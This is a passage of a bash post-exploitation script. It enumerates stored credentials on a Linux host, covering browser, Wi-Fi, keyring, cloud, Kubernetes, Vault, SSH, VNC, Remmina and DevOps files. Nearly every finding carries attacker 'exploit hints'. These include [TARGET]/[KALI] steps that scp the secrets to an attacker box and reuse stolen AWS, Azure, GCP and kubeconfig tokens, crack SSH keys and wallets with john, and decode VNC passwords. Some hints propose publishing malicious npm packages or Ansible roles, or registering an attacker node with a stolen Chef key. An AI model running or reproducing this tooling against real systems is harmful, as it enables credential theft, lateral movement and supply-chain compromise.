    local TB_GLOB="/home/*/.thunderbird/*/ /root/.thunderbird/*/"

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_THUNDERBIRD_LOGINS 85 70 \
        "Thunderbird logins.json READABLE — offline-decryptable with key4.db" \
        "Thunderbird logins.json present but NOT readable" "$TB_REF" "$f"
    done < <(safe_find 20 $TB_GLOB -maxdepth 1 -name 'logins.json' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_THUNDERBIRD_KEY4 85 70 \
        "Thunderbird key4.db READABLE — decrypts logins.json" \
        "Thunderbird key4.db present but NOT readable" "$TB_REF" "$f"
    done < <(safe_find 20 $TB_GLOB -maxdepth 1 -name 'key4.db' -type f 2>/dev/null)

    write_track "P41 enum_browser_creds: complete"
    return 0
}

# P42 : enum_wifi_creds
enum_wifi_creds() {
    write_section "P42 — WIFI SAVED CREDENTIALS"
    check_budget || { write_growl "Budget exceeded"; return 0; }
    write_track "P42 enum_wifi_creds: wpa_supplicant/NetworkManager/netplan/wicd"

    local f
    local WPA_REF NM_REF NP_REF WICD_REF
    WPA_REF="# wpa_supplicant.conf holds plaintext PSK in psk= fields
# Copy the file to attacker box and read psk= / passphrase values there"
    NM_REF="# NetworkManager keyfiles hold psk= under [wifi-security] (plaintext/flags)
# Readable only as root normally (root:root 600); copy to attacker box to read"
    NP_REF="# netplan YAML may embed 'password:' under access-points
# Copy to attacker box; also check /run/NetworkManager & wpa_supplicant it renders"
    WICD_REF="# wicd wireless-settings.conf stores psk/key per-network in plaintext"

    # ---------- wpa_supplicant ----------
    write_track "P42: wpa_supplicant"
    # Fixed path first, then any *.conf under the dir.
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        if [ -r "$f" ]; then
            # READ-ONLY presence test: -q confirms a psk= line exists, prints nothing.
            if grep -qsE '^[[:space:]]*psk=' "$f" 2>/dev/null; then
                add_finding "P42" "WIFI_WPA_SUPPLICANT" 80 "$f" \
                    "wpa_supplicant config READABLE and contains psk= (plaintext PSK present)" "$WPA_REF"
            else
                add_finding "P42" "WIFI_WPA_SUPPLICANT" 60 "$f" \
                    "wpa_supplicant config READABLE but no psk= line detected" "$WPA_REF"
            fi
        elif [ -e "$f" ]; then
            add_finding "P42" "WIFI_WPA_SUPPLICANT" 60 "$f" \
                "wpa_supplicant config present but NOT readable by current user" "$WPA_REF"
        fi
    done < <(printf '%s\n' /etc/wpa_supplicant/wpa_supplicant.conf
             safe_find 15 /etc/wpa_supplicant -maxdepth 1 -name '*.conf' -type f 2>/dev/null)

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- NetworkManager system-connections ----------
    write_track "P42: NetworkManager"
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        if [ -r "$f" ]; then
            if grep -qsE '^[[:space:]]*psk=' "$f" 2>/dev/null; then
                add_finding "P42" "WIFI_NETWORKMANAGER" 80 "$f" \
                    "NetworkManager connection READABLE and contains psk= (plaintext PSK present)" "$NM_REF"
            else
                add_finding "P42" "WIFI_NETWORKMANAGER" 60 "$f" \
                    "NetworkManager connection READABLE (no psk= detected; may use agent-owned secret)" "$NM_REF"
            fi
        elif [ -e "$f" ]; then
            add_finding "P42" "WIFI_NETWORKMANAGER" 60 "$f" \
                "NetworkManager connection present but NOT readable (root:root 600 expected)" "$NM_REF"
        fi
    done < <(safe_find 15 /etc/NetworkManager/system-connections -maxdepth 1 -name '*.nmconnection' -type f 2>/dev/null
             safe_find 15 /etc/NetworkManager/system-connections -maxdepth 1 ! -name '*.nmconnection' -type f 2>/dev/null)

    # Directory-exists but empty/locked signal
    if [ -d /etc/NetworkManager/system-connections ] && [ ! -r /etc/NetworkManager/system-connections ]; then
        add_finding "P42" "WIFI_NETWORKMANAGER_DIR" 60 \
            "/etc/NetworkManager/system-connections" \
            "NetworkManager connections directory exists but NOT readable by current user" "$NM_REF"
    fi

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- netplan ----------
    write_track "P42: netplan"
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        if [ -r "$f" ]; then
            if grep -qsE '(password|psk|auth-?pass)' "$f" 2>/dev/null; then
                add_finding "P42" "WIFI_NETPLAN" 80 "$f" \
                    "netplan YAML READABLE and contains a password/psk field" "$NP_REF"
            else
                add_finding "P42" "WIFI_NETPLAN" 60 "$f" \
                    "netplan YAML READABLE (no obvious password field)" "$NP_REF"
            fi
        elif [ -e "$f" ]; then
            add_finding "P42" "WIFI_NETPLAN" 60 "$f" \
                "netplan YAML present but NOT readable by current user" "$NP_REF"
        fi
    done < <(safe_find 15 /etc/netplan -maxdepth 1 -name '*.yaml' -type f 2>/dev/null)

    # ---------- wicd (legacy) ----------
    write_track "P42: wicd"
    f="/etc/wicd/wireless-settings.conf"
    if [ -r "$f" ]; then
        add_finding "P42" "WIFI_WICD" 80 "$f" \
            "wicd wireless-settings.conf READABLE — plaintext keys per-network" "$WICD_REF"
    elif [ -e "$f" ]; then
        add_finding "P42" "WIFI_WICD" 60 "$f" \
            "wicd wireless-settings.conf present but NOT readable by current user" "$WICD_REF"
    fi

    write_track "P42 enum_wifi_creds: complete"
    return 0
}

# P43 : enum_keyring_creds
enum_keyring_creds() {
    write_section "P43 — KEYRING / WALLET CREDENTIAL STORES"
    check_budget || { write_growl "Budget exceeded"; return 0; }
    write_track "P43 enum_keyring_creds: GNOME Keyring/KWallet/GOA"

    local f d
    local GK_REF KW_REF GOA_REF
    GK_REF="# GNOME Keyring: login.keyring is unlocked by the user's login password
# On a live session: secret-tool search --all   (run as the target user)
# Offline: python3 -c 'import secretstorage; ...' once the keyring is unlocked
# login.keyring can also be cracked offline if the login password is weak"
    KW_REF="# KDE KWallet: kwallet-query -l kdewallet   (list entries, target user)
# Offline: crack the .kwl blob with kwallet2john | john"
    GOA_REF="# GNOME Online Accounts accounts.conf holds OAuth account refs/tokens
# Copy to attacker box; reuse tokens for cloud/mail account access"

    # ---------- GNOME Keyring ----------
    write_track "P43: GNOME Keyring"
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        local kind="KEYRING_GNOME"
        case "$f" in
            */login.keyring) kind="KEYRING_GNOME_LOGIN" ;;
        esac
        if [ -r "$f" ]; then
            add_finding "P43" "$kind" 80 "$f" \
                "GNOME keyring file READABLE — offline crack / unlock with login password" "$GK_REF"
        elif [ -e "$f" ]; then
            add_finding "P43" "$kind" 65 "$f" \
                "GNOME keyring file present but NOT readable (locked for current user)" "$GK_REF"
        fi
    done < <(safe_find 20 /home/*/.local/share/keyrings /root/.local/share/keyrings -maxdepth 1 -name '*.keyring' -type f 2>/dev/null)

    # Directory exists but no readable keyrings
    while IFS= read -r d; do
        [ -z "$d" ] && continue
        if [ -d "$d" ] && [ ! -r "$d" ]; then
            add_finding "P43" "KEYRING_GNOME_DIR" 65 "$d" \
                "GNOME keyrings directory exists but NOT readable by current user" "$GK_REF"
        fi
    done < <(printf '%s\n' /home/*/.local/share/keyrings /root/.local/share/keyrings)

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- KDE KWallet ----------
    write_track "P43: KDE KWallet"
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        if [ -r "$f" ]; then
            add_finding "P43" "KEYRING_KWALLET" 80 "$f" \
                "KDE KWallet file (*.kwl) READABLE — crack offline with kwallet2john" "$KW_REF"
        elif [ -e "$f" ]; then
            add_finding "P43" "KEYRING_KWALLET" 65 "$f" \
                "KDE KWallet file present but NOT readable (locked for current user)" "$KW_REF"
        fi
    done < <(safe_find 20 /home/*/.local/share/kwalletd /root/.local/share/kwalletd -maxdepth 1 -name '*.kwl' -type f 2>/dev/null)

    while IFS= read -r d; do
        [ -z "$d" ] && continue
        if [ -d "$d" ] && [ ! -r "$d" ]; then
            add_finding "P43" "KEYRING_KWALLET_DIR" 65 "$d" \
                "KWallet directory exists but NOT readable by current user" "$KW_REF"
        fi
    done < <(printf '%s\n' /home/*/.local/share/kwalletd /root/.local/share/kwalletd)

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- GNOME Online Accounts (OAuth tokens) ----------
    write_track "P43: GNOME Online Accounts"
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        if [ -r "$f" ]; then
            add_finding "P43" "KEYRING_GOA_ACCOUNTS" 70 "$f" \
                "GNOME Online Accounts accounts.conf READABLE — OAuth account references/tokens" "$GOA_REF"
        elif [ -e "$f" ]; then
            add_finding "P43" "KEYRING_GOA_ACCOUNTS" 65 "$f" \
                "GNOME Online Accounts accounts.conf present but NOT readable" "$GOA_REF"
        fi
    done < <(safe_find 15 /home/*/.config/goa-1.0 /root/.config/goa-1.0 -maxdepth 1 -name 'accounts.conf' -type f 2>/dev/null)

    write_track "P43 enum_keyring_creds: complete"
    return 0
}

# End of browser/wifi/keyring modules (P41/P42/P43)


# P44 — Cloud Provider Credential File Detection
enum_cloud_creds() {
  write_section "CLOUD CREDENTIAL FILES"
  check_budget || { write_growl "Budget exceeded before cloud creds"; return 0; }

  local home_dirs
  home_dirs="$(safe_find 3 /home -maxdepth 1 -mindepth 1 -type d 2>/dev/null)"
  [ -d /root ] && home_dirs="$home_dirs
/root"

  # --- AWS ---
  write_track "P44: checking AWS credential files"
  local aws_files=".aws/credentials .aws/config .boto .s3cfg"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    for af in $aws_files; do
      local fp="$hdir/$af"
      if test -f "$fp" && test -r "$fp"; then
        local score=75
        local exploit_hint="# Config file — may reveal region, output format, profile names"
        case "$af" in
          .aws/credentials)
            score=90
            exploit_hint="# [TARGET] cat ~/.aws/credentials  -- note access key + secret
# [KALI]   mkdir -p ~/.aws && scp user@target:~/.aws/credentials ~/.aws/
# [KALI]   aws sts get-caller-identity
# [KALI]   aws s3 ls"
            ;;
          .boto)
            score=85
            exploit_hint="# [TARGET] cat ~/.boto  -- note embedded keys
# [KALI]   scp user@target:~/.boto ~/
# [KALI]   gsutil ls
# [KALI]   aws s3 ls"
            ;;
          .s3cfg)
            score=85
            exploit_hint="# [TARGET] cat ~/.s3cfg  -- note access_key + secret_key
# [KALI]   scp user@target:~/.s3cfg ~/
# [KALI]   s3cmd ls"
            ;;
          .aws/config)
            score=70
            exploit_hint="# [TARGET] cat ~/.aws/config  -- note profiles and role_arn
# [KALI]   scp user@target:~/.aws/config ~/.aws/
# [KALI]   aws sts assume-role --role-arn <role_arn>  -- pivot via assume-role"
            ;;
        esac
        add_finding "P44" "cloud_cred_file" "$score" "$huser: $af" \
          "Readable cloud credential file: $fp (owner: $huser)" \
          "$exploit_hint"
      fi
    done
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in cloud creds (AWS)"; return 0; }

  # --- Azure ---
  write_track "P44: checking Azure credential files"
  local azure_files=".azure/accessTokens.json .azure/azureProfile.json"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    for af in $azure_files; do
      local fp="$hdir/$af"
      if test -f "$fp" && test -r "$fp"; then
        local score=75
        local exploit_hint="# Azure profile metadata — subscription IDs, tenant info for recon"
        case "$af" in
          .azure/accessTokens.json)
            score=90
            exploit_hint="# [TARGET] cat ~/.azure/accessTokens.json  -- note OAuth tokens
# [KALI]   scp user@target:~/.azure/accessTokens.json ~/.azure/
# [KALI]   az account list
# [KALI]   az vm list  -- tokens may still be valid"
            ;;
          .azure/azureProfile.json)
            score=70
            exploit_hint="# [TARGET] cat ~/.azure/azureProfile.json  -- note subscription + tenant IDs
# [KALI]   az account set -s <sub_id>  -- target specific subscription"
            ;;
        esac
        add_finding "P44" "cloud_cred_file" "$score" "$huser: $af" \
          "Readable Azure credential file: $fp (owner: $huser)" \
          "$exploit_hint"
      fi
    done
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in cloud creds (Azure)"; return 0; }

  # --- GCP ---
  write_track "P44: checking GCP credential files"
  local gcp_files=".config/gcloud/credentials.db .config/gcloud/application_default_credentials.json"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    for gf in $gcp_files; do
      local fp="$hdir/$gf"
      if test -f "$fp" && test -r "$fp"; then
        local score=85
        local exploit_hint="# GCP credentials DB — extract with sqlite3; tokens allow: gcloud auth list / gcloud projects list"
        case "$gf" in
          *application_default_credentials.json)
            score=90
            exploit_hint="# [TARGET] cat application_default_credentials.json  -- note client_id+secret+refresh_token
# [KALI]   scp user@target:<path> ./adc.json
# [KALI]   export GOOGLE_APPLICATION_CREDENTIALS=./adc.json
# [KALI]   gcloud projects list"
            ;;
          *credentials.db)
            score=85
            exploit_hint="# [TARGET] cp credentials.db /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/credentials.db ./
# [KALI]   sqlite3 credentials.db 'SELECT * FROM credentials;'"
            ;;
        esac
        add_finding "P44" "cloud_cred_file" "$score" "$huser: $gf" \
          "Readable GCP credential file: $fp (owner: $huser)" \
          "$exploit_hint"
      fi
    done
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in cloud creds (GCP)"; return 0; }

  # --- Docker ---
  write_track "P44: checking Docker credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.docker/config.json"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P44" "cloud_cred_file" 85 "$huser: .docker/config.json" \
        "Readable Docker config: $fp (owner: $huser)" \
        "# [TARGET] cat ~/.docker/config.json  -- note base64 auth tokens
# [KALI]   scp user@target:~/.docker/config.json ./
# [KALI]   echo <auth> | base64 -d  -- decode user:pass
# [KALI]   docker --config . pull <image>"
    fi
  done <<< "$home_dirs"

  # --- Kubernetes ---
  write_track "P44: checking Kubernetes credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.kube/config"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P44" "cloud_cred_file" 90 "$huser: .kube/config" \
        "Readable kubeconfig: $fp (owner: $huser)" \
        "# [TARGET] cat ~/.kube/config  -- note cluster certs+tokens
# [KALI]   scp user@target:~/.kube/config ./kubeconfig
# [KALI]   export KUBECONFIG=./kubeconfig
# [KALI]   kubectl get pods --all-namespaces"
    fi
  done <<< "$home_dirs"

  if test -f /etc/kubernetes/admin.conf && test -r /etc/kubernetes/admin.conf; then
    add_finding "P44" "cloud_cred_file" 90 "system: /etc/kubernetes/admin.conf" \
      "Readable k8s admin config: /etc/kubernetes/admin.conf" \
      "# [TARGET] cat /etc/kubernetes/admin.conf  -- full cluster admin access
# [KALI]   scp user@target:/etc/kubernetes/admin.conf ./
# [KALI]   kubectl --kubeconfig=admin.conf cluster-info"
  fi

  check_budget || { write_growl "Budget exceeded in cloud creds (k8s)"; return 0; }

  # --- Terraform ---
  write_track "P44: checking Terraform credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.terraform.d/credentials.tfrc.json"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P44" "cloud_cred_file" 85 "$huser: .terraform.d/credentials.tfrc.json" \
        "Readable Terraform credentials: $fp (owner: $huser)" \
        "# [TARGET] cat ~/.terraform.d/credentials.tfrc.json  -- note API tokens
# [KALI]   scp user@target:~/.terraform.d/credentials.tfrc.json ~/.terraform.d/
# [KALI]   terraform state pull  -- state files often contain plaintext secrets"
    fi
  done <<< "$home_dirs"

  # --- HashiCorp Vault ---
  write_track "P44: checking Vault token files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.vault-token"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P44" "cloud_cred_file" 90 "$huser: .vault-token" \
        "Readable Vault token file: $fp (owner: $huser)" \
        "# [TARGET] cat ~/.vault-token  -- note the access token
# [KALI]   export VAULT_TOKEN=<token> VAULT_ADDR=<addr>
# [KALI]   vault secrets list
# [KALI]   vault kv get secret/data"
    fi
  done <<< "$home_dirs"

  write_track "P44: cloud credential detection complete"
}

# P45 — Remote Desktop / Remote Access Credential Detection
enum_remote_desktop_creds() {
  write_section "REMOTE ACCESS CREDENTIAL FILES"
  check_budget || { write_growl "Budget exceeded before remote creds"; return 0; }

  local home_dirs
  home_dirs="$(safe_find 3 /home -maxdepth 1 -mindepth 1 -type d 2>/dev/null)"
  [ -d /root ] && home_dirs="$home_dirs
/root"

  # --- Remmina ---
  write_track "P45: checking Remmina connection files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"

    # Modern path: ~/.local/share/remmina/
    local remmina_modern="$hdir/.local/share/remmina"
    if test -d "$remmina_modern"; then
      local rfiles
      rfiles="$(safe_find 3 "$remmina_modern" -maxdepth 1 -name '*.remmina' -type f 2>/dev/null)"
      local rcount=0
      while IFS= read -r rf; do
        [ -z "$rf" ] && continue
        if test -r "$rf"; then
          rcount=$((rcount + 1))
          [ "$rcount" -le 5 ] && add_finding "P45" "remote_cred_file" 80 "$huser: $(basename "$rf")" \
            "Readable Remmina connection file: $rf (owner: $huser)" \
            "# Remmina .remmina files store server, username, and encrypted password; password encrypted with user's secret but may use weak/default key"
        fi
      done <<< "$rfiles"
      if [ "$rcount" -gt 5 ]; then
        add_finding "P45" "remote_cred_file" 80 "$huser: remmina ($rcount files)" \
          "Found $rcount readable Remmina files in $remmina_modern" \
          "# Multiple saved connections — bulk credential recovery possible with remmina password decryptor"
      fi
    fi

    # Legacy path: ~/.remmina/
    local remmina_legacy="$hdir/.remmina"
    if test -d "$remmina_legacy"; then
      local rfiles
      rfiles="$(safe_find 3 "$remmina_legacy" -maxdepth 1 -name '*.remmina' -type f 2>/dev/null)"
      while IFS= read -r rf; do
        [ -z "$rf" ] && continue
        if test -r "$rf"; then
          add_finding "P45" "remote_cred_file" 80 "$huser: legacy $(basename "$rf")" \
            "Readable legacy Remmina file: $rf (owner: $huser)" \
            "# Legacy Remmina path — same encrypted password format; check pref_secret in remmina.pref"
        fi
      done <<< "$rfiles"
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in remote creds (Remmina)"; return 0; }

  # --- VNC ---
  write_track "P45: checking VNC password files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.vnc/passwd"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P45" "remote_cred_file" 85 "$huser: .vnc/passwd" \
        "Readable VNC password file: $fp (owner: $huser)" \
        "# VNC passwd uses weak DES obfuscation (not encryption); decrypt with: vncpwd $fp\n# Or: python3 -c 'from Crypto.Cipher import DES; ...' (DES key is known: a known fixed 8-byte key)"
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in remote creds (VNC)"; return 0; }

  # --- FreeRDP ---
  write_track "P45: checking FreeRDP credential stores"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fdir="$hdir/.config/freerdp"
    if test -d "$fdir"; then
      local fcount
      fcount="$(safe_find 3 "$fdir" -type f 2>/dev/null | wc -l)"
      if [ "$fcount" -gt 0 ]; then
        # Check for known-hosts and server certs which reveal connection history
        local has_known=0
        test -f "$fdir/known_hosts2" && test -r "$fdir/known_hosts2" && has_known=1
        add_finding "P45" "remote_cred_file" 75 "$huser: .config/freerdp/ ($fcount files)" \
          "Readable FreeRDP config dir: $fdir (owner: $huser, $fcount files, known_hosts: $has_known)" \
          "# FreeRDP config reveals RDP connection targets and saved credentials; check for .rdp files and server fingerprints for lateral movement targets"
      fi
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in remote creds (FreeRDP)"; return 0; }

  # --- SSH Keys (passwordless detection) ---
  write_track "P45: checking for passwordless SSH private keys"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local ssh_dir="$hdir/.ssh"
    test -d "$ssh_dir" || continue

    local keyfiles
    keyfiles="$(safe_find 3 "$ssh_dir" -maxdepth 1 -name 'id_*' -type f ! -name '*.pub' 2>/dev/null)"
    while IFS= read -r kf; do
      [ -z "$kf" ] && continue
      test -r "$kf" || continue

      local kname; kname="$(basename "$kf")"
      # Test if key has no passphrase (read-only test — ssh-keygen -y reads the public key from private, fails if passphrase needed)
      if ssh-keygen -y -P "" -f "$kf" >/dev/null 2>&1; then
        add_finding "P45" "remote_cred_file" 90 "$huser: $kname (NO PASSPHRASE)" \
          "Passwordless SSH private key: $kf (owner: $huser)" \
          "# Key has NO passphrase — immediate use: ssh -i $kf user@target; check $ssh_dir/known_hosts and authorized_keys for pivot targets"
      else
        add_finding "P45" "remote_cred_file" 70 "$huser: $kname (passphrase-protected)" \
          "SSH private key (passphrase-protected): $kf (owner: $huser)" \
          "# Passphrase-protected key — try: ssh2john $kf > hash.txt; john hash.txt --wordlist=rockyou.txt; also check ssh-agent for loaded keys"
      fi
    done <<< "$keyfiles"

    # Check for authorized_keys to map trust relationships
    if test -f "$ssh_dir/authorized_keys" && test -r "$ssh_dir/authorized_keys"; then
      local ak_count
      ak_count="$(wc -l < "$ssh_dir/authorized_keys" 2>/dev/null || echo 0)"
      if [ "$ak_count" -gt 0 ]; then
        add_finding "P45" "remote_access_info" 65 "$huser: authorized_keys ($ak_count entries)" \
          "Readable authorized_keys: $ssh_dir/authorized_keys ($ak_count keys)" \
          "# Shows who can SSH in as $huser — map trust relationships; comments may reveal usernames and hostnames of origin systems"
      fi
    fi

    # Check known_hosts for lateral movement targets
    if test -f "$ssh_dir/known_hosts" && test -r "$ssh_dir/known_hosts"; then
      local kh_count
      kh_count="$(wc -l < "$ssh_dir/known_hosts" 2>/dev/null || echo 0)"
      if [ "$kh_count" -gt 0 ]; then
        add_finding "P45" "remote_access_info" 60 "$huser: known_hosts ($kh_count entries)" \
          "Readable known_hosts: $ssh_dir/known_hosts ($kh_count hosts)" \
          "# Lateral movement targets — hosts this user has connected to; if hashed use ssh-keygen -F <ip> to test specific IPs"
      fi
    fi
  done <<< "$home_dirs"

  write_track "P45: remote access credential detection complete"
}

# P46 — DevOps / CI Credential File Detection
enum_devops_creds() {
  write_section "DEVOPS & CI CREDENTIAL FILES"
  check_budget || { write_growl "Budget exceeded before devops creds"; return 0; }

  local home_dirs
  home_dirs="$(safe_find 3 /home -maxdepth 1 -mindepth 1 -type d 2>/dev/null)"
  [ -d /root ] && home_dirs="$home_dirs
/root"

  # --- Git ---
  write_track "P46: checking Git credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"

    # git-credentials — plaintext URLs with passwords
    local fp="$hdir/.git-credentials"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .git-credentials" \
        "Readable git credentials file: $fp (owner: $huser)" \
        "# Contains plaintext https://user:password@host URLs; use creds for: Git repo access, may reuse passwords on other services"
    fi

    # gitconfig — may reference credential helpers, tokens
    fp="$hdir/.gitconfig"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P46" "devops_cred_file" 70 "$huser: .gitconfig" \
        "Readable git config: $fp (owner: $huser)" \
        "# May contain credential.helper settings, GitHub tokens in [url] insteadOf, user email for OSINT; check for 'token', 'oauth', 'helper store'"
    fi
  done <<< "$home_dirs"

  # System-level gitconfig
  if test -f /etc/gitconfig && test -r /etc/gitconfig; then
    add_finding "P46" "devops_cred_file" 70 "system: /etc/gitconfig" \
      "Readable system gitconfig: /etc/gitconfig" \
      "# System-wide git config — may reveal internal Git server URLs and global credential helpers"
  fi

  check_budget || { write_growl "Budget exceeded in devops creds (Git)"; return 0; }

  # --- NPM ---
  write_track "P46: checking NPM credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.npmrc"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .npmrc" \
        "Readable NPM config: $fp (owner: $huser)" \
        "# Typically contains _authToken for npm registry; use: npm --userconfig=$fp whoami / publish malicious packages; token may also work for private GitHub packages"
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in devops creds (NPM)"; return 0; }

  # --- Python PyPI ---
  write_track "P46: checking PyPI credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.pypirc"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .pypirc" \
        "Readable PyPI config: $fp (owner: $huser)" \
        "# Contains PyPI/private registry username+password in plaintext; use: twine upload with stolen creds / access private package index"
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in devops creds (PyPI)"; return 0; }

  # --- Maven ---
  write_track "P46: checking Maven credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local fp="$hdir/.m2/settings.xml"
    if test -f "$fp" && test -r "$fp"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .m2/settings.xml" \
        "Readable Maven settings: $fp (owner: $huser)" \
        "# Contains <server> blocks with repository credentials (may be plaintext or master-password encrypted); also reveals internal Nexus/Artifactory URLs"
    fi

    # Maven master password
    local mp="$hdir/.m2/settings-security.xml"
    if test -f "$mp" && test -r "$mp"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .m2/settings-security.xml" \
        "Readable Maven security settings: $mp (owner: $huser)" \
        "# Contains master password for decrypting settings.xml server passwords; with both files: mvn --decrypt on each server entry"
    fi
  done <<< "$home_dirs"

  check_budget || { write_growl "Budget exceeded in devops creds (Maven)"; return 0; }

  # --- Ansible ---
  write_track "P46: checking Ansible credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"

    # Ansible vault password file — check env and common locations
    local ansible_dir="$hdir/.ansible"
    if test -d "$ansible_dir"; then
      # Check for vault password file
      local vp="$ansible_dir/vault_password"
      if test -f "$vp" && test -r "$vp"; then
        add_finding "P46" "devops_cred_file" 85 "$huser: .ansible/vault_password" \
          "Readable Ansible vault password file: $vp (owner: $huser)" \
          "# Contains the password to decrypt ansible-vault encrypted files; use: ansible-vault decrypt <file> --vault-password-file=$vp"
      fi

      # Check for galaxy token
      local gt="$ansible_dir/galaxy_token"
      if test -f "$gt" && test -r "$gt"; then
        add_finding "P46" "devops_cred_file" 75 "$huser: .ansible/galaxy_token" \
          "Readable Ansible Galaxy token: $gt (owner: $huser)" \
          "# Token for Ansible Galaxy — may allow uploading malicious roles"
      fi
    fi

    # Check ansible.cfg for vault_password_file directive
    local acfg="$hdir/.ansible.cfg"
    if test -f "$acfg" && test -r "$acfg"; then
      add_finding "P46" "devops_cred_file" 75 "$huser: .ansible.cfg" \
        "Readable Ansible config: $acfg (owner: $huser)" \
        "# May contain vault_password_file path, become_pass, or connection credentials; check [defaults] and [privilege_escalation] sections"
    fi
  done <<< "$home_dirs"

  # Check environment for ANSIBLE_VAULT_PASSWORD_FILE
  local anvpf="${ANSIBLE_VAULT_PASSWORD_FILE:-}"
  if [ -n "$anvpf" ]; then
    if test -f "$anvpf" && test -r "$anvpf"; then
      add_finding "P46" "devops_cred_file" 85 "env: ANSIBLE_VAULT_PASSWORD_FILE" \
        "ANSIBLE_VAULT_PASSWORD_FILE env points to readable file: $anvpf" \
        "# Env var points to vault password — use: ansible-vault decrypt <encrypted_file> --vault-password-file=$anvpf"
    else
      add_finding "P46" "devops_cred_file" 70 "env: ANSIBLE_VAULT_PASSWORD_FILE (not readable)" \
        "ANSIBLE_VAULT_PASSWORD_FILE env set to: $anvpf (exists but not readable or missing)" \
        "# Env var set but file not accessible — may become readable after privilege escalation"
    fi
  fi

  # Also check /etc/ansible/ansible.cfg
  if test -f /etc/ansible/ansible.cfg && test -r /etc/ansible/ansible.cfg; then
    add_finding "P46" "devops_cred_file" 75 "system: /etc/ansible/ansible.cfg" \
      "Readable system Ansible config: /etc/ansible/ansible.cfg" \
      "# System-wide Ansible config — check vault_password_file, become settings, and connection credentials"
  fi

  check_budget || { write_growl "Budget exceeded in devops creds (Ansible)"; return 0; }

  # --- Chef ---
  write_track "P46: checking Chef credential files"
  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"
    local chef_dir="$hdir/.chef"
    test -d "$chef_dir" || continue

    # knife.rb — Chef server config
    local kr="$chef_dir/knife.rb"
    if test -f "$kr" && test -r "$kr"; then
      add_finding "P46" "devops_cred_file" 80 "$huser: .chef/knife.rb" \
        "Readable Chef knife config: $kr (owner: $huser)" \
        "# Contains Chef server URL, client name, and path to client key; reveals infrastructure management endpoints"
    fi

    # PEM keys — Chef client/validation keys
    local pem_files
    pem_files="$(safe_find 3 "$chef_dir" -maxdepth 1 -name '*.pem' -type f 2>/dev/null)"
    while IFS= read -r pf; do
      [ -z "$pf" ] && continue
      if test -r "$pf"; then
        local pname; pname="$(basename "$pf")"
        local score=85
        local exploit_hint="# Chef client private key; use with knife.rb: knife node list / knife data bag show <bag> — full infrastructure control"
        case "$pname" in
          *validator*|*validation*)
            score=85
            exploit_hint="# Chef VALIDATION key — allows registering new nodes; use: knife client create attacker-node -f /tmp/attacker.pem"
            ;;
        esac
        add_finding "P46" "devops_cred_file" "$score" "$huser: .chef/$pname" \
          "Readable Chef PEM key: $pf (owner: $huser)" \
          "$exploit_hint"
      fi
    done <<< "$pem_files"
  done <<< "$home_dirs"

  # --- Bonus: CI/CD Token Files ---
  write_track "P46: checking CI/CD token files"
